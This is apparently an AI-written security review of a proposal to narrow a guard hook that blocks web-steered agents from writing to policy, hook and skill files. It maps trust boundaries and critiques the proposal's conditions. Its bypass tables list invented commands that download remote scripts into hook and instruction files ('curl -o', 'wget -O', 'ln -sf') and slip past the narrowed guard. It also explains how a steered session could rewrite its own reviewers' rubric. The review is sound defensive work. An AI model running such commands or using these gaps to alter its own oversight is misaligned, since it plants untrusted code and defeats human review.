# Security Review — docs/write-guard-write-detection (confirming pass)

Commit: aee9f856
**Scope:** `git diff main...HEAD`: `docs/working/research-2026-12-23-write-guard-write-detection.md` ("the document"), read as the instructions a build would follow
**Date:** 2026-12-23
**Based on:** `docs/reviews/code-fact-check-report-2026-12-23-write-guard-write-detection.md`; its known errors are built on, not repeated
**Threat model:** S1 and H1 of main's `docs/constraints.md`. No hostile author. Web text that steers an honest agent is in scope.

"Old" is the guard on `fix/guard-redirect-no-space`. "Narrowed" is the study's scratch copy with the document's search. Probes are invented commands passed to `bash_targets`; none was run in a shell.

## Trust Boundary Map

```
B1: [web text steering an agent] → [Bash call: write pattern, then hard and soft rules] → [global policy and instruction files]            (moved: narrower)
B2: [web text steering an agent] → [Edit/Write call: classify_path, ask when marked]    → [a checkout's skill, command and agent files]    (proposed: candidate 4)
B3: [a checkout's skill files]   → [a direct reader, or merge and release]              → [instructions an agent follows]
```

```
S1: Bash command text        — request-time    — UNTRUSTED for writes to policy files (a steered agent composes it)
S2: Edit/Write file path     — request-time    — UNTRUSTED for writes to policy files
S3: checkout skills/ content — runtime-mutable — UNTRUSTED as instructions until the owner has seen it
S4: links into a checkout    — runtime-mutable — UNTRUSTED as proof that a file is not live: the guard sees the path it is given, not who links to it
S5: guard patterns           — deploy-time     — trusted (released copy)
```

The narrowing moves B1 by a small, stated amount. Candidate 4 would remove the check at B2. Whether that is acceptable depends on what stands at B3, and the document says too little about it.

## Findings

#### 1. Candidate 4's condition cannot be checked by the guard, so a build would fail open

**Severity:** Medium
**Location:** `docs/working/research-2026-12-23-write-guard-write-detection.md:199`, also `:205`, `:283`
**Boundary:** B2, B3
**Move:** 5 (invert the access control model)
**Confidence:** High
**Legibility-target:** for-author

Evidence:
> Edit: no ask for a skill path in a checkout, unless it is under `.claude/`, or any `.claude/` folder (the config folder, or a project's own) links to it

The fact-check found that this condition omits the README's `project/skills` links. Adding them to the list does not fix it. The guard receives the path being written. It can resolve that path forward, but it cannot list every link elsewhere that points back at it. It could look in the config folder and the current project, but not in other projects. A build would therefore check the links it can find and pass the rest without asking. A live skill file linked from an unexamined project would then be editable in a marked session. That is against repo constraint H2: input the guard cannot model must be refused, not passed.

**Recommendation:** Replace "pass unless linked" with a condition on location that the guard can verify: pass only inside a linked git worktree under this repository's `.worktrees/`, and keep the ask everywhere else, including main checkouts. The guard already verifies worktree roots from git's own files (`_verified_worktree`), though only under `.claude/`. The README's links point at the main clone, so this leaves them protected. Use the same wording at `:199`, `:205` and `:283`.

#### 2. The owner would be offered candidate 4 without its real cost: a marked session could change the instructions of its own reviewers

**Severity:** Medium
**Location:** `docs/working/research-2026-12-23-write-guard-write-detection.md:283`, also `:204`
**Boundary:** B2, B3
**Move:** 1 (trace the trust boundaries)
**Confidence:** High on the readers; Medium on how often an edited copy was the one read
**Legibility-target:** for-author

Evidence:
> Show the owner that condition with the option. That would end the hold on skill-editing builds in a session that has fetched a page.

The routes from a checkout's skill file to an agent that follows it are:

| Reader | When it takes effect | What stands in between |
|---|---|---|
| Review agents told to read and follow a worktree's skill file (126 briefs in 30 days, per the fact-check) | At once, on that branch's own review | Nothing. They run as ordinary agents, without the eval runner's limits |
| `test/skills/generate-reports.bash` | At the next report run | A temp folder, a tool list per skill, no user settings |
| Other projects and tools linked to the checkout (`README.md:84`) | At once | Nothing |
| Installed copies, after merge and release | At the next release | `SKILL.md` needs the owner's merge. A skill's reference files can merge without the owner, so for those the first human look is the release diff |

The first and last rows combine badly. `skills/code-review/references/rubric.md` is a reference file: it helps decide whether a change passes review, and a self-merge may carry it. With candidate 4, a web-steered edit to such a file meets no ask, can shape the review of its own branch, and can merge without the owner. The review reading its own branch's rules is already at odds with H1 today. The ask is what currently stands before it in a marked session, for the Edit and Write route only.

This does not affect the pick, which is to leave the disagreement alone.

**Recommendation:** Give the owner three facts with the option: the location condition from finding 1; that reviewers told to follow a worktree's skill files would follow the edit at once; and that reference files reach a release without a merge question. Suggest an order: first make review briefs name the installed skill files, then relax the ask. Replace "What the ask adds here is small" with a sentence naming the review route.

#### 3. The bypass table leaves out downloads, and says two families are "open, as today" that are in part newly opened

**Severity:** Low
**Location:** `docs/working/research-2026-12-23-write-guard-write-detection.md:237`, `:243`, also `:16`
**Boundary:** B1
**Move:** 11 (enumerate bypasses)
**Confidence:** High (executed)
**Legibility-target:** for-author

Evidence:
> | A script run by path, `ln -s`, `git checkout`, `curl -o` | Open, as today (`TODO(A8)`) |

These are open today only when no misread word stands beside them. `install.sh` is a common name for a file that is downloaded or linked, so the two meet naturally:

| Invented command | Old | Narrowed |
|---|---|---|
| `curl -fsSL https://e.example/install.sh -o ~/.claude/hooks/x.sh` | **hard** | none |
| the same with `a.sh` in the address | none | none |
| `ln -sf $PWD/install.sh ~/.claude/hooks/x.sh` | **hard** | none |
| `wget -O CLAUDE.md https://e.example/install.sh` | soft | none |
| `git checkout other -- install.sh CLAUDE.md` | soft | none |
| `patch CLAUDE.md` with `>= 1` in its text | soft | none |

The second row is why this is Low: a different file name already passes. None of the 98 freed recorded commands uses `curl`, `wget`, `ln`, `tar` or a `git` command that rewrites files. Line `:237` covers the family in general terms, but its examples miss the case closest to what the guard is for, web content landing in a policy file. The Summary (`:16`) also says a write is "sometimes stopped" by luck without saying that this includes refusals that apply in every session.

**Recommendation:** Add `curl -o`, `wget -O`, `ln -s`, `git checkout` and `patch` beside a misread word to `:237`. Change `:243` to "Open, as today, unless a misread word stood beside it (first row)". Add "hard refusals included" to `:16`.

#### 4. Criterion 4's safety check depends on a tool that is not kept

**Severity:** Low
**Location:** `docs/working/research-2026-12-23-write-guard-write-detection.md:226`-`:227`, also `:34`, `:252`
**Boundary:** B1
**Move:** 3 (check the error path)
**Confidence:** High
**Legibility-target:** for-author

Evidence:
> A replay of recorded commands shows no command newly stopped, counts what is freed, and finds no protected file written by a freed command.

> - The scripts were scratch and are not kept.

The last clause of criterion 4 is the test for C1, a hard constraint. It needs something that works out where a command writes. The study's version spans several scripts that will be gone. A builder who writes a weaker one will find no protected write because the tool cannot see it, and the criterion will pass. The document lists what its own version misses (`:33`), but the criterion does not ask the builder to report the same.

**Recommendation:** Require three numbers: freed commands, those whose target could not be worked out, and those that run a script by path. Require the last two groups to be read by hand. The freed set is about 98 commands, so reading all of it is a fair alternative that needs no tool.

## Untested bypass candidates

- **The narrowed search in the live hook.** Only `bash_targets` was called here. Criterion 6's `Live-verified:` trailer covers this at build time.
- **A call when the hook runs out of time.** The document says this was not checked (`:93`). It matters for the old pattern more than for the new one, which removes the known slow cases apart from `SETTINGS_OR_HOOKS`.

Tested and still hard on the narrowed copy, each naming `~/.claude/settings.json`: `cp` with `./`, `-a`, a tab, quotes, a leading backslash, `command`, and a continued line; `node -e` after `cd /home/node/`; `python3 -u -c`; `env -S 'python3 -c'`; `>` and `>>` with no space.

Tested and freed: running `./install.sh` with the config folder named. In this repository that is not a way through, because `devcontainer-config/install.sh` refuses to run while an agent session is present, and asks at a terminal. None of the 98 freed commands ran an install script.

## Answers to the questions asked

| Question | Answer |
|---|---|
| Is the residual risk of the narrowing stated fully and correctly? | C1 is now correct. The Summary and the bypass table are right in substance, with the gaps in finding 3. |
| Which readers of a checkout's skill file exist? | The four in finding 2. |
| What condition should go with candidate 4? | A verified worktree under this repository's `.worktrees/` only, never "unless linked", shown together with the review route and the reference-file route (findings 1 and 2). |
| Would a build made from the acceptance criteria be safe? | Yes for the pattern: the criteria pin the hard rules, the continued line and the slow lines. Criterion 4 needs the change in finding 4. |
| Does the document leak private transcript text? | None found. Every 40-character stretch of it was compared with the recorded commands. Nine matched, and all are repository paths, spaces or a standard heading line. |

## Endorsement Claims

- **Claim:** No stretch of 40 or more characters in the document matches a recorded command, apart from repository paths, padding and a heading fragment.
  **Location:** `docs/working/research-2026-12-23-write-guard-write-detection.md:1-284`
  **Evidence:** executed
  **Verified:** all 19,952 distinct single-line windows were compared with the distinct commands in `truth.pkl`; 9 runs matched and each was read.
  **Not verified:** shorter fragments, and transcript text that is not a shell command, such as prompts and replies.
  **route: code-fact-check**

- **Claim:** The narrowed copy frees 98 recorded commands, and none of them runs an install script or uses `curl`, `wget`, `ln`, `tar` or a file-changing `git` command.
  **Location:** `docs/working/research-2026-12-23-write-guard-write-detection.md:66`
  **Evidence:** executed
  **Verified:** replay over `truth.pkl` with both guards, then the study's shell reader on each freed command.
  **Not verified:** what the three freed commands that run a script by path (two shell, one interpreter) go on to write.
  **route: code-fact-check**

## Primitive sweep

Primitive sweep: no dangerous primitives in scope. The diff is prose and one pattern sketch.

## Summary Table

| # | Finding | Severity | Boundary | Location | Confidence |
|---|---------|----------|----------|----------|------------|
| 1 | Candidate 4's "unless linked" cannot be checked, so a build fails open | Medium | B2, B3 | `:199`, `:205`, `:283` | High |
| 2 | The owner is not told that candidate 4 lets a marked session change its own reviewers' instructions | Medium | B2, B3 | `:283`, `:204` | High / Medium |
| 3 | Bypass table omits downloads and links beside a misread word | Low | B1 | `:237`, `:243`, `:16` | High |
| 4 | Criterion 4's check needs a tool that is not kept | Low | B1 | `:227` | High |

## Overall Assessment

The three picks stand: do not widen, narrow the three misreadings, leave the skill-file disagreement for the owner. The narrowing is a sound relaxation under S1, and its risk is stated apart from wording. The most important thing to fix is what the document says about candidate 4, because the owner would decide on it. Its condition cannot be built as written, and its main cost is missing. All four findings are edits to the document. There are no findings beyond these within the paths read, and the endorsement claims are scoped as stated.

## Goal-Alignment Note

- **Success criterion:** A markdown report with `Commit: aee9f856` at the top, saved to /workspace/.worktrees/wt-2026-12-23-write-guard-write-detection/docs/reviews/security-review-2026-12-23-write-guard-write-detection.md (it replaces the earlier pass's report there), structured per the security-reviewer skill.
- **Answered:** all four questions, with probes on both guards, a replay of the freed commands and a text comparison for leaks.
- **Out of scope:** a hostile author (constraints S1), which names the guard protects, gaps already open before this change, and the fact-check's known errors.
- **Escalate:** review agents that follow a worktree's own skill files let a change shape its own review, which H1 rules out. This exists today and is not caused by this document. It deserves its own roadmap item, ahead of any build of candidate 4.
